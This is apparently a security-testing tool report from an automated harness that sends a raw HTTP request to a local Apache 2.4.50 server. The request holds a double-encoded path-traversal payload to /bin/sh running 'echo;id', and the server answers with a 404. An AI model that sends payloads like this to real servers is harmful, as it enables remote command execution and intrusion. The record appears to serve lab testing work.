# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-1
- **Call ID**: 3ETZ4rfPUWMItoVGCPz1UAq6HSD

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: "no"
keyword: uid
method: GET
packet: |
    GET /cgi-bin/.%%32%65/.%%32%65/.%%32%65/bin/sh?echo;id HTTP/1.1
    Host: 127.0.0.1:32835
    User-Agent: Mozilla/5.0
    Accept: */*
    Connection: close
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [GET] http://127.0.0.1:32835/cgi-bin/.%25%2532%2565/.%25%2532%2565/.%25%2532%2565/bin/sh%3Fecho;id (https=false)
[info] request packet (147 bytes):
GET /cgi-bin/.%%32%65/.%%32%65/.%%32%65/bin/sh?echo;id HTTP/1.1
Host: 127.0.0.1:32835
User-Agent: Mozilla/5.0
Accept: */*
Connection: close


[info] remote 127.0.0.1:32835 is open
[info] dns: 2.349µs, connect: 523.388µs, server: 1.299567ms, total: 2.841494ms
[info] response: HTTP/1.1 404 Not Found (body size: 196)
[info] request packet [size:147] saved to /home/djx/yakit-projects/temp/http-request-1038531572.txt
[info] response packet [size:374] saved to /home/djx/yakit-projects/temp/http-response-2971403718.txt
[info] response packet (374 bytes):
HTTP/1.1 404 Not Found
Date: Sun, 31 May 2026 05:12:11 GMT
Server: Apache/2.4.50 (Unix)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 196

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
</body></html>

[info] searching keyword pattern: uid
``````````

## STDERR

(empty)
